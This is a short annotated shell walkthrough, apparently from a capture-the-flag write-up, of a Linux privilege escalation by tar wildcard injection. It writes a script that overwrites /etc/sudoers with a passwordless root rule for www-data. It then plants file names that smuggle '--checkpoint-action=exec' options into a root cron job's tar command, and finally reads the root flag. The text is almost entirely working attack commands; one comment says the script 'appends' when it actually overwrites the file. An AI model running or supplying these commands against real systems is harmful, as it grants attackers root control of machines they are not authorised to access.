# What it does: create a script that appends a NOPASSWD sudoers entry for www-data.
# Why here: prepare the privilege escalation payload to be triggered by tar's checkpoint feature.
echo 'echo "www-data ALL=(root) NOPASSWD: ALL" > /etc/sudoers' > privesc.sh

# What it does: create tar checkpoint-action and checkpoint trigger files.
# Why here: abuse the wildcard glob so tar interprets these filenames as command-line flags.
echo "/var/www/html"  > "--checkpoint-action=exec=sh privesc.sh"
echo "/var/www/html"  > --checkpoint=1

# (wait for cron tick)

# What it does: verify the new sudoers entry was written.
# Why here: confirm privilege escalation succeeded before reading the root flag.
sudo -l
sudo cat /root/root.txt
